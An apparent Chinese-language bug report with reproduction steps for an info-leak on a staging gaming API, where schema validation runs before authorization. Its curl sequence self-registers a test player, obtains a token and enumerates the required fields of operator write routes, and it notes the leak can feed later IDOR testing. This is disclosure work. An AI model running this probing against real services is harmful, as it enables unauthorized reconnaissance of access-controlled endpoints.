# Rubyscion/Scion staging：operator 写路由 schema 校验先于鉴权（未授权 schema 泄露）

## 结论先行
- 根因：Fastify 路由把 JSON schema 校验（preValidation/preHandler 前段）放在权限检查之前。
- 现象：低权限玩家 Bearer + `{}` → `400 {"code":"FST_ERR_VALIDATION"}`，报文逐字段点名 operator 接口必填字段。
- 边界：补齐合法 body 后仍是 `403 {"message":"Invalid permissions"}`，**权限墙未绕过**。severity=low，定性 info-leak / improper authorization ordering。
- 价值：等于拿到 operator 写接口的半份请求 schema，可用于精确构造后续 IDOR / 参数污染 / 权限边界测试。

## 前置条件
1. `Site-Domain: player-portal.staging.rubyscion.tech` —— staging 唯一白名单值（不要用生产值）。
2. staging 玩家 Firebase 项目开放邮箱自助注册：
   - 先 `GET /player/session/authconfig?userType=player` 看 `enabledProviders` 是否含 `email`。
3. 自建测试邮箱（example.com 即可）+ 强口令，**不要使用真实玩家账号**。
4. 全程 `curl --noproxy '*'` 直连（走本地代理可能落到不同边缘/vhost），浏览器 UA，请求间隔 ≥1s。

## 复现步骤

### 0) 基线：确认站点头正确
```bash
API=https://api.staging.rubyscion.tech
SD='player-portal.staging.rubyscion.tech'
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -A "$UA" \
  -H "Site-Domain: $SD" "$API/player/session/authconfig?userType=player"
# 期望 200 + firebaseConfig；404/403 ⇒ Site-Domain 值不对
```

### 1) 取 Firebase idToken（自助注册）
```bash
KEY='<FIREBASE_WEB_API_KEY>'   # 从 /player/session/authconfig 的 firebaseConfig.apiKey 取
EMAIL="qa$(date +%s).$(openssl rand -hex 2)@example.com"
curl -s --noproxy '*' -A "$UA" -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"Qa!Str0ng-Passw0rd\",\"returnSecureToken\":true}"
# 期望 200 identitytoolkit#SignupNewUserResponse，含 idToken
```

### 2) 注册玩家
```bash
curl -s -i --noproxy '*' -A "$UA" -X POST "$API/player/account/register" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester","attribution":{"raw":{"url":"https://player-portal.staging.rubyscion.tech/","referrer":"","userAgent":"'"$UA"'"}}}'
# 期望 201 {"accountCreated":true}
```

### 3) 换 sessionToken（低权限玩家 Bearer）
```bash
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/session/open" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player","attribution":{"raw":{"url":"https://player-portal.staging.rubyscion.tech/"}}}'
# 期望 200 {"sessionToken":"eyJ..."}；JWT claims: userUUID=<uuid>, siteId=<uuid>
```

### 4) 对照组：证明 token 有效
```bash
curl -s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  -H "Authorization: Bearer <sessionToken>" "$API/player/account"
# 期望 200 {"id":"<userUUID>","name":"QA Tester"}
```

### 5) 主判据：operator 写路由空 body → 400 回吐 schema
```bash
# /iam-ops 账号创建
curl -s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  -H "Authorization: Bearer <sessionToken>" -H 'Content-Type: application/json' \
  -X POST "$API/iam-ops/accounts" -d '{}'
# 期望 400 {"message":"body must have required property 'firstname'","code":"FST_ERR_VALIDATION"}

# 逐字段补齐：firstname → lastname → email
# 补齐后应为 403 {"message":"Invalid permissions","code":"403"}（权限未绕过）
```

### 6) 链式枚举其余 operator 写路由（每条都是「空 body → 报错点名 → 补字段 → 下一个」）
```bash
P='-s --noproxy "*" -A '"$UA"' -H "Site-Domain: '"$SD"'" -H "Authorization: Bearer <sessionToken>" -H "Content-Type: application/json"'

# 权限授予：permissions[].role + subject
curl $P -X POST "$API/iam-ops/accounts/<uuid>/permissions" -d '{}'
#   → 400 'permissions' ; {"permissions":[{"role":"PLAYER_READ"}]} → 400 'subject'

# 玩家标签 / 封禁（build 15608 新增）
curl $P -X POST "$API/player-ops/players/<uuid>/tags" -d '{}'  # → 400 'tag'
curl $P -X POST "$API/player-ops/players/<uuid>/ban"  -d '{}'  # → 400 'isBanned'

# 站点游戏（build 15608 新增）：链式 name → provider → gameTile
curl $P -X POST "$API/site-ops/games" -d '{}'

# 购买包：slug
curl $P -X POST "$API/site-ops/purchase-packs" -d '{}'
```

## 判据汇总
| 观察 | 判定 |
|---|---|
| 空 body 返回 400 + `FST_ERR_VALIDATION` + `body must have required property '<字段>'` | schema 校验在鉴权前，成立 |
| 按报错补字段后从 400 变 403 `Invalid permissions` | 权限墙存在，仅 schema 泄露，severity 维持 low |
| 同 Bearer `GET /player/account` 200 回显本人 | token/站点头有效，排除误判 |
| 空 body 直接 400 语法错误（非 required property） | Content-Type/JSON 问题，重发 |
| 路由 404 | Site-Domain 或 build 版本不符（该路由为 15608 新增） |

## 已枚举字段
- `/iam-ops/accounts`: firstname, lastname, email
- `/iam-ops/accounts/{uuid}/permissions`: permissions[].role, permissions[].subject
- `/player-ops/players/{uuid}/tags`: tag
- `/player-ops/players/{uuid}/ban`: isBanned
- `/site-ops/games`: name, provider, gameTile
- `/site-ops/purchase-packs`: slug

## 与已知缺陷的关系
与生产环境同款鉴权顺序缺陷同根因；本条为 staging（build 1.0.0-15608）复现与扩展，新增 `/player-ops/players/{id}/ban`、`/site-ops/games` 两条 build 15608 写路由。生产侧结论应另条记录，不要混用本条的端口/站点头。
